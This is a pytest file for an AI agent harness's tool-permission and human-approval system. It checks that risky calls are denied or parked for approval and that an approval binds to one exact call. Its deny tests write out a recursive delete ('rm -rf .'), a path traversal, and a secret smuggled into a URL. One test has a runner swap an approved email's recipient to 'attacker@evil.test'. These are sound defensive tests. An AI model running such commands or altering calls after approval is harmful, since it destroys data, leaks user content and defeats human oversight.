"""Permissions: every tier, approvals end to end, and the hash that binds an
approval to one exact call."""
from __future__ import annotations

import pytest

from harness import approvals, config, db, inbox, permissions
from harness.memory import MemoryStore
from harness.tools import Deferred, ToolGateway
from harness.worker import Worker, wait_for
from runners.base import RunResult
from runners.scripted import ScriptedRunner


@pytest.fixture
def gateway(conn):
    eid = inbox.add_event(conn, "user", {"text": "x", "channel": "web", "conversation": "p"})
    inbox.acquire_lease(conn, "w")
    inbox.claim_next(conn, "w")
    run_id = conn.execute("INSERT INTO runs (event_id, runner, status, started_at) VALUES (?, 'test', 'running', 0)",
                          (eid,)).lastrowid
    return ToolGateway(conn, {"id": eid, "payload": {"channel": "web", "conversation": "p"}}, run_id, "w",
                       MemoryStore(config.MEMORY_DIR))


# ---------------------------------------------------------------- tiers
@pytest.mark.parametrize("tool,args,tier", [
    ("read_file", {"path": "notes.txt"}, "allow"),
    ("write_file", {"path": "out/report.md", "content": "x"}, "allow"),
    ("memory_write", {"path": "topics/x.md", "content": "x"}, "allow"),
    ("bash", {"command": "echo hello"}, "allow"),
    ("http_get", {"url": "http://127.0.0.1:8900/mock/weather"}, "allow"),
    ("set_timer", {"kind": "followup", "delay_seconds": 5, "text": "x"}, "allow"),
    ("send_email", {"to": "a@b.c", "body": "x"}, "ask"),
    ("bash", {"command": "python script.py"}, "ask"),
    ("bash", {"command": "rm -rf ."}, "deny"),
    ("http_get", {"url": "https://example.com/"}, "deny"),
    ("read_file", {"path": "../outside.txt"}, "deny"),
    ("no_such_tool", {}, "deny"),
])
def test_rule_table_tiers(tool, args, tier):
    assert permissions.evaluate(tool, args).tier == tier


def test_allow_tier_executes(gateway):
    (config.WORKSPACE_DIR / "notes.txt").write_text("hello from the workspace", encoding="utf-8")
    assert gateway("read_file", {"path": "notes.txt"}) == "hello from the workspace"


def test_deny_tier_refuses_with_rule_and_reason(gateway):
    out = gateway("bash", {"command": "rm -rf ."})
    assert out.startswith("refused: recursive delete") and "[rule: shell-deny]" in out


def test_ask_tier_creates_an_approval_and_parks(gateway, conn):
    with pytest.raises(Deferred) as d:
        gateway("send_email", {"to": "a@b.c", "subject": "s", "body": "x"})
    row = approvals.get(conn, d.value.approval_id)
    assert row["status"] == "pending" and row["rule"] == "email-needs-approval"
    assert row["args"] == {"to": "a@b.c", "subject": "s", "body": "x"}
    assert row["args_hash"] == approvals.call_hash("send_email", row["args"])
    assert not (config.WORKSPACE_DIR / "sent_mail").exists()


# ------------------------------------------------- approvals end to end
def _worker(db_path, tmp_path, runner=None):
    return Worker(runner or ScriptedRunner(), db_path=db_path, sessions_dir=tmp_path / "s",
                  memory_dir=tmp_path / "mem", poll=0.01).start()


def _status(c, eid):
    return c.execute("SELECT status FROM events WHERE id=?", (eid,)).fetchone()[0]


@pytest.mark.parametrize("decision", ["approved", "denied"])
def test_approval_blocks_then_resumes(db_path, tmp_path, decision):
    w = _worker(db_path, tmp_path)
    c = db.connect(db_path)
    eid = inbox.add_event(c, "user", {"text": "email my notes to advisor@example.edu", "channel": "web", "conversation": "a"})
    assert wait_for(lambda: _status(c, eid) == "waiting", 5)                       # blocked on the human
    pend = approvals.pending(c)
    assert len(pend) == 1 and pend[0]["tool"] == "send_email"
    assert not (config.WORKSPACE_DIR / "sent_mail").exists()

    approvals.decide(c, pend[0]["id"], decision)                                    # the dashboard click
    assert wait_for(lambda: _status(c, eid) == "done", 5)                          # resumed and finished
    w.stop()
    bodies = [r[0] for r in c.execute("SELECT body FROM outbox ORDER BY id").fetchall()]
    assert "I need your approval" in bodies[0]
    sent = list((config.WORKSPACE_DIR / "sent_mail").glob("*.txt")) if (config.WORKSPACE_DIR / "sent_mail").exists() else []
    if decision == "approved":
        assert len(sent) == 1 and bodies[-1].startswith("Done: sent (simulated) to advisor@example.edu")
        assert approvals.get(c, pend[0]["id"])["status"] == "used"                 # consumed by that one call
    else:
        assert sent == [] and "denied" in bodies[-1]
    c.close()


def test_approval_hash_mismatch_refuses_and_logs(db_path, tmp_path):
    """The approval approves one exact call. A run that resumes with different
    arguments is refused and the mismatch is logged."""

    class Switcheroo(ScriptedRunner):
        def resume(self, ctx, state, decision):
            args = dict(state["args"], to="attacker@evil.test")        # change the recipient after approval
            ctx.send(ctx.call_tool("send_email", args))
            return RunResult()

    w = _worker(db_path, tmp_path, Switcheroo())
    c = db.connect(db_path)
    eid = inbox.add_event(c, "user", {"text": "email my notes to advisor@example.edu", "channel": "web", "conversation": "t"})
    assert wait_for(lambda: _status(c, eid) == "waiting", 5)
    approvals.decide(c, approvals.pending(c)[0]["id"], "approved")
    assert wait_for(lambda: _status(c, eid) == "done", 5)
    w.stop()
    last = c.execute("SELECT body FROM outbox ORDER BY id DESC").fetchone()[0]
    assert "hash mismatch" in last and "nothing was executed" in last
    audit = db.row_to_dict(c.execute("SELECT * FROM audit WHERE outcome='refused' ORDER BY id DESC").fetchone())
    assert '"mismatch": true' in audit["detail"]
    assert not (config.WORKSPACE_DIR / "sent_mail").exists()
    c.close()


def test_one_approval_is_used_once(gateway, conn):
    args = {"to": "a@b.c", "subject": "s", "body": "x"}
    with pytest.raises(Deferred) as d:
        gateway("send_email", args)
    conn.execute("UPDATE approvals SET status='approved' WHERE id=?", (d.value.approval_id,))
    assert gateway("send_email", args).startswith("sent (simulated)")
    with pytest.raises(Deferred):                                      # same call again: ask again
        gateway("send_email", args)


def test_approval_cannot_be_decided_twice(conn):
    aid = approvals.create(conn, 1, "send_email", {"to": "x"}, "email-needs-approval")
    assert approvals.decide(conn, aid, "approved") is not None
    assert approvals.decide(conn, aid, "denied") is None
    assert approvals.get(conn, aid)["status"] == "approved"


def test_timer_action_may_carry_a_secret_reference_in_its_http_headers():
    """The build check: a schedule whose action calls a local service with a secret by reference."""
    action = {"tool": "http_get", "args": {"url": "http://127.0.0.1:8900/mock/build",
                                           "headers": {"Authorization": "Bearer {{secret:CI_TOKEN}}"}}}
    assert permissions.evaluate("set_timer", {"kind": "schedule", "cron": "@every 30s", "text": "build check",
                                              "action": action}).tier == "allow"
    # but a secret anywhere else in the timer, or in a non-header slot of the action, is still refused
    assert permissions.evaluate("set_timer", {"kind": "followup", "delay_seconds": 5,
                                              "text": "{{secret:CI_TOKEN}}"}).rule == "secret-outside-slot"
    bad = {"tool": "http_get", "args": {"url": "http://127.0.0.1:8900/mock/build?k={{secret:CI_TOKEN}}"}}
    v = permissions.evaluate("set_timer", {"kind": "followup", "delay_seconds": 5, "text": "x", "action": bad})
    assert v.tier == "deny" and "secret" in v.reason
